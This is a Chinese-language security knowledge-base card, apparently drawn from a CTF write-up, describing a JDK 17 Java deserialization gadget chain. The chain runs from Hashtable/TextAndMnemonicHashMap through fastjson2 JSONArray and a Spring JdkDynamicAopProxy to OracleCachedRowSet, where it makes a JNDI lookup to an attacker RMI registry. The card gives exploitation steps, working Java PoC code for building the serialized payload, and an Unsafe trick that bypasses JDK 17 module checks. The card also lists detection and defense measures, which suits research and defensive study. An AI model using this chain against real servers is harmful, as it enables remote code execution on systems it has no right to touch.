---
id: web-java-deser-fastjson2-jsonarray-jdkaopproxy-oracle-rowset-jndi
title: JDK17 原生反序列化 Hashtable/TextAndMnemonic 触发 fastjson2 JSONArray.toString：用 JdkDynamicAopProxy 代理 RowSetInternal 稳定调用 OracleCachedRowSet.getConnection 打 RMI JNDI
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: fastjson2-jsonarray-textandmnemonic-oracle-rowset-jndi
tags:
- java
- deserialization
- fastjson2
- jsonarray
- hashtable
- swing
- textandmnemonichashmap
- jndi
- rmi
- oracle
- ojdbc
- spring-aop
- proxy
- jdk17
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1073
  verified_at: '2026-12-11T19:58:28+08:00'
  notes: 已对照原文与17张截图核对：DBController/dbtest 反序列化入口、Utils.deserialize、pom（JDK17/tomcat10.1.31/ojdbc11/batik-swing）、OWG_1_42_OracleCachedRowSet 调 getCursorName 抛异常、RowSetInternal.getConnection、getConnectionInternal 的 validateJNDIName 与 lookup、BeanFactory 调 JSVGCanvas.setURI 栈、fat jar 下 URLClassPath 只在本地 jar 找 EventListenerInitializer 而失败、源码部署弹计算器，均与卡片一致；已修正卡片两处小误：JSVGCanvas.setURL 改为 setURI（实际方法名），RowSetInternal 接口描述不再称只声明两个方法；dedup 判 likely_duplicate 的对象仅为 Hashtable+TextAndMnemonic 任意 toString 原语卡，本卡为 fastjson2 JSONArray + JdkDynamicAopProxy + OracleCachedRowSet 的完整 JNDI 链，--force append_scenario 理由成立；fat jar 半链边界已在卡内注明；未本机复现 PoC
url: /docs/web/java/deserialization/jndi/web-java-deser-fastjson2-jsonarray-jdkaopproxy-oracle-rowset-jndi/
draft: false
kb_aliases:
- fastjson2 JSONArray 触发 getter
- TextAndMnemonicHashMap 触发 JSONArray.toString
- OracleCachedRowSet getConnection JNDI
- JdkDynamicAopProxy 稳定 getter
- RowSetInternal 代理
- getCursorName 干扰绕过
- JDK17 Unsafe module 改写
---

# 一句话结论

JDK 17 应用存在原生反序列化入口、classpath 同时有 fastjson2、ojdbc11 与 spring-aop 时，可以用 JDK 自带的 `Hashtable + UIDefaults$TextAndMnemonicHashMap` 在反序列化阶段触发 `com.alibaba.fastjson2.JSONArray.toString()`；JSONArray 序列化元素会按 getter 反射对象，若元素是 `OracleCachedRowSet`，直接放会先命中会抛异常的 `getCursorName()` 导致链路中断——改用 Spring 的 `JdkDynamicAopProxy` 以 `RowSetInternal` 接口生成动态代理指向 `OracleCachedRowSet`，fastjson2 只会看到接口上的 `getConnection()` 并稳定转发到目标方法，经 `getConnectionInternal → InitialContext.lookup(dataSourceName)` 发起 JNDI 注入；生成端再用 `Unsafe` 把相关类的 `Class.module` 改写为 java.base 以绕过 JDK 17 模块反射限制。

# 原理

- **入口是原生反序列化而非 fastjson 解析**：控制器把参数 Base64 解码后直接 `new ObjectInputStream(...).readObject()`；fastjson2 在这里只作为"toString → 反射 getter"的序列化器被借用，不涉及 AutoType。
- **Hashtable/TextAndMnemonic 触发任意 toString**：`Hashtable.readObject` 逐条 `reconstitutionPut`，桶内 key 相同时执行 `e.key.equals(key)`；把两个哈希布局一致的 `javax.swing.UIDefaults$TextAndMnemonicHashMap` 作为 key，比较进入 `AbstractMap.equals → m.get(key)`，而 `TextAndMnemonicHashMap.get` 会对 key 调用 `toString()`。把 `JSONArray` 作为该 map 的 key 并置空值分支，即可在反序列化时调用 `JSONArray.toString()`。
- **JSONArray.toString 为什么会调 getter**：fastjson2 序列化数组元素时为元素类型生成 ObjectWriter，按 bean 属性收集 getter 并逐一反射调用（把对象写成 JSON 字段）。因此数组元素若是 JDBC RowSet，会触发其 getXxx()。
- **为什么直接放 OracleCachedRowSet 会失败**：`OracleCachedRowSet` 实现了大量 bean getter，fastjson2 按属性枚举时会先调用到 `getCursorName()`，该方法直接抛 `SQLException`（不支持游标名），序列化中断，链走不到 `getConnection()`。这与 Jackson 调用 `TemplatesImpl` getter 不稳定的问题同类。
- **JdkDynamicAopProxy 如何稳定触发**：`OracleCachedRowSet` 实现了 `javax.sql.RowSetInternal`，该接口声明了 `getParams()`、`getConnection()` 等方法。用 Spring AOP 的 `JdkDynamicAopProxy` 构造 InvocationHandler（`AdvisedSupport.setTarget(oracleCachedRowSet)`），再 `Proxy.newProxyInstance(..., new Class[]{RowSetInternal.class}, handler)` 得到动态代理；fastjson2 对这个代理只看到接口方法，调用 `getConnection()` 时由 InvocationHandler 直接转发到目标对象的 `getConnection()`，不会再碰 `getCursorName()`，从而稳定到达 JNDI sink。
- **sink 是 InitialContext.lookup**：`OracleCachedRowSet.getConnection()` 调 `getConnectionInternal()`，对 `dataSourceName` 做 JNDI 查找；`dataSourceName` 设为 `rmi://host:port/name` 即可让目标向攻击者 RMI registry 取回 `Reference`（文章用 RMI 命名空间；同类链中该方法对协议名有校验，ldap 未必可用）。RMI 返回 Tomcat `BeanFactory` + Batik `JSVGCanvas.setURI` 的 `ResourceRef`，即可续接本地工厂 setter RCE（见关联卡）。
- **JDK 17 模块限制**：生成端对 `Unsafe`、`TextAndMnemonicHashMap` 等 java.base 内部成员做 `setAccessible` 会被模块系统拒绝；可用 `Unsafe.objectFieldOffset(Class.class.getDeclaredField("module"))` 取偏移，再 `getAndSetObject(当前类, offset, Object.class.getModule())` 把生成器类的 module 改成 java.base，借"类属于 java.base"的身份通过访问检查（只影响生成 payload 的 JVM）。

# 触发条件

- 目标存在可控的原生 Java 反序列化入口（`ObjectInputStream.readObject` 或等价封装）。
- JDK 17 左右的运行环境；classpath 含 `ojdbc11`（OracleCachedRowSet）、`fastjson2`（JSONArray/ObjectWriter）、`spring-aop`（JdkDynamicAopProxy/AdvisedSupport）、Swing 类（TextAndMnemonicHashMap，桌面 JDK 自带）。
- 目标可向攻击者发起 JNDI 查找（`dataSourceName` 通过 `validateJNDIName`，文章使用 `rmi://`；出网或可回连 RMI registry）。
- 生成端可执行 `Unsafe` 改写 module（或改用 `--add-opens` 等其它方式）以完成 payload 构造。
- JNDI 出口依赖目标本地工厂与 gadget（如 Tomcat BeanFactory + Batik），否则只能到 JNDI 查找/二次反序列化。

# 利用步骤

1. 生成端构造 sink 对象：`OracleCachedRowSet.setDataSourceName("rmi://attacker:1097/remoteobj")`。
2. 用 `JdkDynamicAopProxy` 以 `RowSetInternal` 接口为 `OracleCachedRowSet` 生成动态代理（避免 `getCursorName` 干扰）。
3. 构造触发链：两个 `UIDefaults$TextAndMnemonicHashMap`（反射无构造器创建），分别放入 `JSONArray`（元素为第 2 步的代理）并设置相同 `loadFactor`，作为 key 放入 `Hashtable`，再把两个 map 中同一 key 的值置 null 以进入 `get` 的 `toString` 分支。
4. JDK 17 下先用 `Unsafe` 把生成器类的 `Class.module` 改成 java.base，保证反射构造/序列化不被模块系统拦截。
5. `ObjectOutputStream` 序列化 Hashtable，Base64 后提交到反序列化入口；目标端反序列化时触发 JSONArray.toString → 代理 getConnection → RMI JNDI 查找。
6. 在 RMI registry 返回 `ResourceRef("org.apache.batik.swing.JSVGCanvas", ..., "org.apache.naming.factory.BeanFactory", ...)` 并把 `URI` 指向恶意 SVG，续接 BeanFactory setter 链完成 RCE（详见关联卡）。

# PoC

触发链构造（核心逻辑，省略 import/异常处理）：

```java
// 1) sink + 接口代理
OracleCachedRowSet rowSet = new OracleCachedRowSet();
rowSet.setDataSourceName("rmi://127.0.0.1:1097/remoteobj");

AdvisedSupport support = new AdvisedSupport();
support.setTarget(rowSet);
Constructor<?> c = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy")
    .getDeclaredConstructor(AdvisedSupport.class);
c.setAccessible(true);
InvocationHandler handler = (InvocationHandler) c.newInstance(support);
Object proxy = Proxy.newProxyInstance(
    handler.getClass().getClassLoader(), new Class[]{RowSetInternal.class}, handler);

// 2) JSONArray 包元素
com.alibaba.fastjson2.JSONArray arr = new com.alibaba.fastjson2.JSONArray();
arr.add(proxy);

// 3) Hashtable + TextAndMnemonicHashMap 触发 toString
Map m1 = (Map) createWithoutConstructor(
    Class.forName("javax.swing.UIDefaults$TextAndMnemonicHashMap"));
Map m2 = (Map) createWithoutConstructor(
    Class.forName("javax.swing.UIDefaults$TextAndMnemonicHashMap"));
m1.put(arr, "yy");
m2.put(arr, "zZ");
setSuperField(m1, "loadFactor", 1);   // 让两个 map 哈希布局一致
setSuperField(m2, "loadFactor", 1);
Hashtable ht = new Hashtable();
ht.put(m1, 1);
ht.put(m2, 1);
m1.put(arr, null);                    // 进入 get 的 toString 分支
m2.put(arr, null);

// 4) 序列化提交
byte[] payload = serialize(ht);       // ObjectOutputStream.writeObject(ht)
```

JDK 17 module 改写（生成端）：

```java
Unsafe unsafe = (Unsafe) Unsafe.class.getDeclaredField("theUnsafe").get(null);
long off = unsafe.objectFieldOffset(Class.class.getDeclaredField("module"));
unsafe.getAndSetObject(Generator.class, off, Object.class.getModule());
```

# 变体与关联

- 同一 sink 的另一条触发链（Jackson POJONode/EventListenerList + JDK 动态代理，同样受 JDK17 模块限制）见 [[web-java-deserialization-jndi-oracle-rowset-jdk17-pojo-proxy-rmi]]；本卡是 fastjson2/TextAndMnemonic 触发变体，两者触发对象图与依赖不同。
- 触发原语：[[web-java-deserialization-jdk-hashtable-textandmnemonic-tostring]]（Hashtable+TextAndMnemonic 任意 toString）。
- fastjson2 序列化调 getter 与 JdkDynamicAopProxy 代理思路：[[web-java-deserialization-fastjson2-serialize-getter-templates-proxy-bypass]]。
- 同类 Hashtable/TextAndMnemonic → JSONArray → OracleCachedRowSet JNDI 的产品化案例：[[web-java-deserialization-finebi-v5-jsonarray-jackson-oracle-rowset-jndi]]（其 JSONArray 为 Jackson 体系）。
- JNDI 出口续接：[[web-java-deserialization-jndi-batik-jsvgcanvas-beanfactory-svg-jar]]（BeanFactory + JSVGCanvas.setURI + 远程 SVG/jar）。
- 边界：Batik JSVGCanvas 从 SVG 引用远程 jar 加载 `EventListenerInitializer` 时，若目标以 fat jar 方式部署，`jar:` 协议只在本地 jar 内解析、找不到远程类，RCE 会失败；源码/目录方式部署（classpath 指向 BOOT-INF/lib 等目录）可成功。该坑点对续接链成立与否很关键。

# 检测与防御

- 检测：反序列化流中出现 `Hashtable`/`UIDefaults$TextAndMnemonicHashMap`/`JSONArray`/`OracleCachedRowSet`/动态代理组合；`OracleCachedRowSet.getConnectionInternal` 相关 JNDI 查找日志；目标进程向陌生 RMI/LDAP 地址出站；fastjson2 JSONArray 内含 JDBC RowSet 类型。
- 防御：反序列化白名单/ObjectInputFilter，封禁 `com.sun.rowset`/`oracle.jdbc.rowset`、`javax.swing.UIDefaults*`、fastjson2 JSONArray 等非业务类；JDK 17 保持强封装并避免 `--add-opens` 滥用（Unsafe 改写 module 属生成端技巧，目标端防护重点是输入流过滤）；关闭不必要的 RMI/JNDI 出站；升级/加固 Tomcat 本地工厂面（限制 BeanFactory 类名与 setter）。
- 说明：本链为 CTF 场景，在目标上打通到 JNDI 触发 BeanFactory setter（JSVGCanvas.setURI）环节，最终 RCE 受部署形态（fat jar）影响；severity 记 high（JNDI 注入 + 可续接本地工厂 RCE），confidence high（有反序列化触发与 setURI 栈截图）。
